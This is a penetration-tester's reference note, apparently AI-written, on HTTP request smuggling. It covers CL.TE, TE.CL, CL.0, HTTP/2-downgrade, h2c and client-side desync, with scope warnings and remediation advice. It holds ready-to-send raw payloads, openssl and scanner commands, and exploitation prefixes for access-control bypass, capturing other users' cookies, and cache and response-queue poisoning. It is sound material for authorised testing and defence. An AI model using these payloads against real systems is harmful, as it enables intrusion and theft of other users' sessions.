# HTTP Request Smuggling

#RequestSmuggling #HTTPDesync #CLTE #TECL #CL0 #H2Downgrade #h2c #ClientSideDesync #WebAppAttacks #BurpSuite #smuggler #h2csmuggler #TurboIntruder

## What is this?

An HTTP/1.1 message has two ways to say where its body ends, `Content-Length` (CL) and `Transfer-Encoding: chunked` (TE), and one or both can be absent. When a front end (CDN, load balancer, reverse proxy, WAF) and a back end **disagree on where a request ends**, the leftover bytes on a reused back-end connection get prepended to **the next request**, which may be another user's. That desync is the whole bug class. Reach for it whenever there is more than one HTTP hop in front of the app, which is almost always on a real engagement. It yields front-end access-control bypass, capture of other users' requests, cache poisoning, and response-queue hijacking. Pairs with [[Techniques/SNI & Host Routing Attacks|SNI & Host Routing Attacks]] (the same front-end/back-end disagreement, on `Host`), [[Techniques/WebSockets|WebSockets]] (upgrade-tunnel smuggling), [[Class notes/HTB Academy/CPTS v2 (claude)/Web Attacks|Web Attacks]], and [[Services/Web Services/HTTP-HTTPS|HTTP/HTTPS]].

---

## Tools

| Tool | Use |
|---|---|
| [[Tools/Web/Burpsuite\|Burp Suite]] + **HTTP Request Smuggler** (BApp) | The reference scanner: CL.TE/TE.CL, CL.0, H2 downgrade, client-side desync, and v3 parser-discrepancy detection. Repeater for manual confirmation |
| **Turbo Intruder** (BApp, see [[Tools/Web/Burpsuite\|Burp Suite]]) | Precise timing and request queueing. Ships smuggling scripts (`smuggle.py`, the 2025 `0cl-find-offset`) |
| [[Tools/Web/smuggler\|smuggler]] | Fast HTTP/1.1 CL.TE / TE.CL sweep across a host or endpoint list, using `Transfer-Encoding` obfuscations |
| [[Tools/Web/h2csmuggler\|h2csmuggler]] | h2c upgrade smuggling: tunnel HTTP/2 past the proxy to the back end |
| [[Tools/Web/openssl\|openssl]] `s_client` / `ncat --ssl` | Send exact bytes, with no client "fixing" your `Content-Length` |

> [!warning] **Scope and blast radius.** A confirmed desync means **your bytes land in other users' requests**. Confirmation probes can make a real user's request fail, and exploitation probes can capture their cookies. Get explicit sign-off for active desync testing, test at low traffic, use your own `/404`-style canaries rather than state-changing paths, and stop at proof.

---

## The core desync (CL.TE)

```mermaid
sequenceDiagram
  autonumber
  participant A as Attacker
  participant F as Front end (uses CL)
  participant B as Back end (uses TE)
  participant V as Victim
  A->>F: POST / with CL 35 and TE chunked<br/>body = 0, blank line, GET /404 ...
  F->>B: forwards all 35 bytes on a pooled connection
  Note over B: chunked body ends at "0"<br/>"GET /404 ... X-Ignore: X" is left in the buffer
  V->>F: GET /account
  F->>B: same pooled connection
  Note over B: parses "GET /404 ... X-Ignore: XGET /account"
  B-->>V: 404 (the victim gets the smuggled request's response)
```

### Length-interpretation notation

`<front end>.<back end>` = which length mechanism each side honours (PortSwigger notation; `0` = implicit zero-length body, `H2` = HTTP/2 framing).

| Class | Front end | Back end | Typical cause |
|---|---|---|---|
| **CL.TE** | `Content-Length` | `Transfer-Encoding` | Front end doesn't support or ignores chunked; back end prefers TE per RFC |
| **TE.CL** | `Transfer-Encoding` | `Content-Length` | Back end ignores TE (or doesn't recognise an obfuscated TE) |
| **TE.TE** | TE | TE | Both support TE, but one is tricked by **obfuscation** (`Transfer-Encoding : chunked`, `chunked, identity`, tab/`\x0b` padding…), which reduces to CL.TE or TE.CL |
| **CL.0** | CL | ignores the body (implicit 0) | Back end doesn't expect a body on that route: static files, redirects, some `GET`/`OPTIONS` handlers |
| **0.CL** | ignores the body | CL | Reversed CL.0. Deadlocks until an "early-response gadget" breaks it (Kettle 2025) |
| **TE.0** | TE | ignores the body | Same as CL.0 with a chunked body |
| **H2.CL / H2.TE / H2.0** | HTTP/2 framing | CL / TE / 0 after **downgrade** to HTTP/1.1 | The front end speaks HTTP/2 to you but rewrites to HTTP/1.1 upstream and passes your `content-length` / `transfer-encoding` through |
| **H2 CRLF injection** | HTTP/2 (binary, so `\r\n` in a value is legal) | HTTP/1.1 after downgrade | A `\r\n` inside an H2 header value becomes a new header line or a new request upstream |
| **h2c smuggling** | forwards `Upgrade: h2c` | speaks h2c | The proxy turns into a blind tunnel. See [[#h2c upgrade smuggling]] |
| **CSD** (client-side desync) | – (the browser is the "front end") | ignores the body | A single server desyncs the **victim browser's own connection**. No proxy needed |

---

## Detection

### 1. Automated sweep first

```bash
# Broad HTTP/1.1 CL/TE sweep over discovered endpoints (fast, timing-based)
cat endpoints.txt | python3 smuggler.py -x -q -l smuggler.log
```

In Burp, right-click a request, choose **Extensions → HTTP Request Smuggler → Smuggle probe** (or *CL.0*, *H2 probe*, *CSD probe* entries as listed in your version), and read the findings in **Dashboard / Issues**. Run it on several distinct routes per host, since back ends often differ by path.

> [!tip] A clean timing sweep is **not** a negative. Timeout probes are heavily fingerprinted and blocked by WAFs. Kettle's 2025 research moved HTTP Request Smuggler **v3** to **parser-discrepancy detection** (does a header become visible or hidden to one hop: V-H / H-V) for exactly this reason. Re-test interesting hosts in Burp even when smuggler says `OK`.

### Burp settings for manual work

| Setting | Why |
|---|---|
| Repeater → **untick "Update Content-Length"** | Otherwise Burp rewrites your deliberate `CL` |
| Inspector → Request attributes → **Protocol: HTTP/1** | Burp negotiates HTTP/2 when available, and CL/TE payloads need HTTP/1.1 |
| Repeater → **`\n` (show non-printables)** | Makes the `\r\n` pairs visible. Counting bytes is the whole game |
| **Send group** in sequence, single connection | Needed for CL.0 / CSD. Separate connections for classic CL.TE/TE.CL |

### 2. Timing probes

Test **CL.TE first**. A TE.CL probe sent to a CL.TE chain leaves a stray byte in the back end's buffer and breaks the next user's request.

```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

**CL.TE:** the front end forwards 4 bytes (`1\r\nA`), and the back end waits for the next chunk. **A delay of about the back end's timeout means CL.TE.** (A TE.CL front end rejects this outright, because `X` isn't a valid chunk size.)

```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

**TE.CL:** the front end forwards only `0\r\n\r\n` (5 bytes), and the back end waits for byte 6. **A delay means TE.CL.**

### Confirm with differential responses

A timing hit is a candidate. Proof is a **normal request getting a response it shouldn't**. Send the attack request, then **immediately** a normal request on a separate connection, and repeat a few times, because pooled connections are shared non-deterministically.

**CL.TE: the normal request gets a 404**

```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

The body is 35 bytes: `0\r\n\r\nGET /404 HTTP/1.1\r\nX-Ignore: X`, with **no** trailing CRLF. The victim's request line is absorbed into the `X-Ignore` value.

**TE.CL: the normal request gets a 404**

```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

5d
GET /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


```

The outer `CL: 4` covers `5d\r\n`. `0x5d` = 93 = the chunk from `GET` through `x=1`. The inner `Content-Length: 15` is larger than `x=1`, so it swallows the start of the next request. The body **must** end in `0\r\n\r\n`.

> [!note] Every payload in this note was byte-counted with Python (CL 4 / 6 / 35 / 4 / 32 / 54, chunk `0x5d`). If you edit the smuggled line, recount: in Python, `len(body)` for CL and `hex(len(chunk))` for chunk sizes.

### Raw sending without Burp

```bash
# CL.TE differential, sending exact bytes. Run the "normal" request right after it
printf 'POST / HTTP/1.1\r\nHost: target.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 35\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /404 HTTP/1.1\r\nX-Ignore: X' \
  | openssl s_client -quiet -connect target.com:443 -servername target.com

printf 'GET / HTTP/1.1\r\nHost: target.com\r\nConnection: close\r\n\r\n' \
  | openssl s_client -quiet -connect target.com:443 -servername target.com 2>/dev/null | head -1
```

Use `ncat --ssl target.com 443` instead of `openssl` if you prefer, or plain `nc` for `http://`. **Don't use `curl`.** It recomputes or rejects conflicting `Content-Length` / `Transfer-Encoding` headers.

---

## TE obfuscation (turning TE.TE into CL.TE / TE.CL)

If both hops support chunked encoding, find a `Transfer-Encoding` spelling that **one** of them ignores. These are the families [[Tools/Web/smuggler|smuggler]]'s configs automate:

| Obfuscation | Example |
|---|---|
| Space or tab before the colon | `Transfer-Encoding : chunked`, `Transfer-Encoding\t:\tchunked` |
| Odd whitespace in the value | `Transfer-Encoding:\x0bchunked`, `Transfer-Encoding: chunked\r` |
| Leading-space header (obs-fold) | ` Transfer-Encoding: chunked`, `X: X\n Transfer-Encoding: chunked` |
| List values | `Transfer-Encoding: chunked, identity`, `Transfer-Encoding: cow, chunked` |
| Duplicate header | `Transfer-Encoding: chunked` + `Transfer-Encoding: x` |
| Case / quoting | `TRANSFER-ENCODING: CHUNKED`, `Transfer-Encoding: "chunked"` |
| High / control bytes | `Transf\x82r-Encoding`, `Transfer-Encoding:\xffchunked` |

---

## CL.0 and the 2025 "desync endgame" classes

**CL.0** needs no TE at all. Find a route whose back-end handler **ignores the body**: static assets, redirects, endpoints that answer before reading the body. Send the request below, then a normal request **on the same connection** (Burp: *Send group in sequence, single connection*):

```http
POST /static/app.css HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length: 32

GET /404 HTTP/1.1
X-Ignore: X
```

The 32 bytes are `GET /404 HTTP/1.1\r\nX-Ignore: X\r\n`. If the second, normal request in the group returns a 404, the back end treated your body as the start of the next request.

From [Kettle, *HTTP/1.1 must die* (Black Hat USA 2025)](https://portswigger.net/research/http1-must-die):

| Technique | Gist |
|---|---|
| **0.CL** | The front end ignores the body and the back end waits on CL, so both deadlock. It's escaped with an **early-response gadget** (a back-end route that responds without reading the body). The **double desync** then converts 0.CL into an exploitable CL.0. Practice: Web Security Academy lab *0.CL request smuggling* |
| **Expect-based** | `Expect: 100-continue`, vanilla or obfuscated, drives 0.CL **and** CL.0 desyncs in front ends that mishandle the interim response (e.g. Akamai, CVE-2025-32094) |
| **V-H / H-V discrepancies** | A header *visible* to one hop and *hidden* from the other. This is the detection primitive behind HTTP Request Smuggler v3 |

---

## HTTP/2 downgrade

When the edge speaks HTTP/2 to you and HTTP/1.1 upstream, the H2 framing gives the request's true length, but anything you put in headers may be passed through into the HTTP/1.1 rewrite.

| Variant | What to send (Burp Repeater over **HTTP/2**, header edits in **Inspector**) |
|---|---|
| **H2.CL** | Add `content-length: 0`. The body (`GET /404 HTTP/1.1\r\nX-Ignore: X`) is forwarded and the back end treats it as the next request |
| **H2.TE** | Add `transfer-encoding: chunked` (forbidden in H2, but some edges forward it), with body `0\r\n\r\nGET /404 HTTP/1.1\r\nX-Ignore: X` |
| **CRLF in a header value** | Inspector → add a header whose value contains `\r\n` (Shift+Enter), e.g. `foo: bar\r\nTransfer-Encoding: chunked`. A **pseudo-header** injection (`:path` / `:method` containing `\r\n` plus a full request) can split the request outright |

> [!note] Kettle notes that pure HTTP/2 implementation bugs are rarely exploitable on their own. The risk lives in the **downgrade** to HTTP/1.1. End-to-end HTTP/2 to the back end removes most of this table.

---

## h2c upgrade smuggling

A proxy that forwards `Upgrade: h2c` + `HTTP2-Settings` to an h2c-capable back end becomes a **blind tunnel**. Everything after the upgrade bypasses the proxy's path ACLs and header rewriting. It works through HTTPS edges.

```bash
python3 h2csmuggler.py -x https://target.com/api/ --test             # does this route forward h2c?
python3 h2csmuggler.py -x https://target.com/api/ http://localhost/admin   # fetch a blocked path through it
```

The same class appears via `Upgrade: websocket` when a proxy tunnels a failed WebSocket handshake. See [[Techniques/WebSockets#8. WebSocket Smuggling (HTTP Upgrade Abuse)|WebSocket smuggling]].

---

## Client-side desync (browser-powered)

There's no front end here: a **single server** that ignores the body on some route (CL.0 behaviour) lets an attacker page make the **victim's browser** desync its own connection. A `fetch()` with a body to that route over a keep-alive connection, followed by a navigation, makes the browser's next request on that connection carry the attacker's prefix. Impact: stored-XSS-like effects on the victim's own session, or session capture on sites with no proxy at all.

- Detect with HTTP Request Smuggler's **CSD** probe, then confirm in a real browser (Chrome DevTools → Network → *Connection ID* column, which shows connection reuse).
- Pre-conditions to check: the route ignores `Content-Length` when sent from a browser, the response is fast (no body read), and the connection stays open.

---

## Exploitation

Once a desync is confirmed, the smuggled prefix is chosen for impact. All of these are CL.TE examples; adjust the framing for the confirmed class.

| Goal | Smuggled prefix | Notes |
|---|---|---|
| **Bypass front-end access control** | `GET /admin HTTP/1.1` + `Host: localhost` | The front end blocked `/admin`; the back end trusts whatever reaches it |
| **Reveal front-end rewriting** | `POST` to a route that **reflects a parameter**, with an inner CL larger than your parameter | The next request, including the headers the front end adds (`X-Forwarded-For`, `X-SSL-Client-CN`, internal auth headers), is reflected back to you. Re-use those headers in later smuggled requests |
| **Capture other users' requests** | `POST` to a **storing** endpoint (comment, profile field) with the parameter **last** and a big inner CL | The victim's request, including its cookies, becomes the stored value. **High impact. Stop at one capture of a test account if possible** |
| **Deliver reflected XSS without interaction** | A request with an XSS payload in a reflected header (e.g. `User-Agent`) | The next random user gets the XSS response |
| **Web cache poisoning / deception** | A request whose response gets cached under the *next* request's URL | Persistent. Coordinate with the client before attempting |
| **Response queue poisoning** | A **complete** smuggled request (no trailing absorb) | Responses go out of step and users receive each other's responses. Very disruptive, so prove it on a staging host |

**Front-end ACL bypass (CL.TE):**

```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 54
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
X-Ignore: X
```

The body is 54 bytes: `0\r\n\r\nGET /admin HTTP/1.1\r\nHost: localhost\r\nX-Ignore: X`. Send it, then a normal `GET /` and look for the admin page in **that** response.

> [!tip] If the smuggled request gets "duplicate Host header" errors, push the victim's headers into a body instead of a header: end the prefix with `Content-Type: application/x-www-form-urlencoded`, `Content-Length: 10`, a blank line, and `x=`. This is also the shape used for the capture and reflection rows above.

---

## Remediation & reporting

| Control | Effect |
|---|---|
| **HTTP/2 end-to-end** (front end to back end) | Removes length ambiguity. Kettle's primary recommendation |
| Front end **normalises or rejects** ambiguous requests: both CL+TE, obfuscated TE, invalid CL, `\r\n` in H2 headers | Kills CL.TE / TE.CL / H2 injection at the edge |
| Back end rejects bodies on methods or routes that don't take them | Kills CL.0 / CSD |
| Disable upstream connection reuse | Breaks the "next request" link, at a throughput cost |
| AWS ALB: `routing.http.desync_mitigation_mode = strictest` + `routing.http.drop_invalid_header_fields.enabled = true` | ALB-specific hardening, called out in the 2025 research |
| Don't forward `Upgrade: h2c` (nginx: don't pass `$http_upgrade` / `Connection: upgrade` on non-WebSocket locations) | Kills h2c smuggling |
| Prefer mainstream servers (nginx/Apache) on both hops; patch the edge | Niche parsers produce most discrepancies |

**Evidence for the report:** the class (CL.TE etc.), the exact attack and normal request pair with byte counts, the reproducibility rate (e.g. "6/10 attempts"), and impact shown with your own test account only. Severity is driven by what the prefix achieves (ACL bypass, request capture), not by the desync itself.

---

## Quick Reference

| Goal | Payload / Command |
|---|---|
| Sweep endpoints (HTTP/1.1) | `cat endpoints.txt \| python3 smuggler.py -x -q -l smuggler.log` |
| Burp scan | Right-click → Extensions → HTTP Request Smuggler → Smuggle probe |
| CL.TE timing | `CL: 4` + TE, body `1\r\nA\r\nX` → delay |
| TE.CL timing | `CL: 6` + TE, body `0\r\n\r\nX` → delay (test **after** CL.TE) |
| CL.TE confirm | `CL: 35`, body `0\r\n\r\nGET /404 HTTP/1.1\r\nX-Ignore: X` → next request 404s |
| TE.CL confirm | `CL: 4`, body `5d\r\n<93-byte GET /404 + CL:15 + x=1>\r\n0\r\n\r\n` |
| CL.0 | `POST /static/x.css` with body `GET /404 HTTP/1.1\r\nX-Ignore: X\r\n`, same-connection group |
| H2.CL | Repeater over HTTP/2, `content-length: 0`, smuggled request in the body |
| h2c | `python3 h2csmuggler.py -x https://target/api/ --test` |
| Raw exact bytes | `printf '...' \| openssl s_client -quiet -connect host:443 -servername host` |
| Burp must-dos | Untick *Update Content-Length*, set Protocol HTTP/1, show `\n` |

---

*Created: 2026-11-06*
*Updated: 2026-11-06*
*Model: claude-opus-5-5*
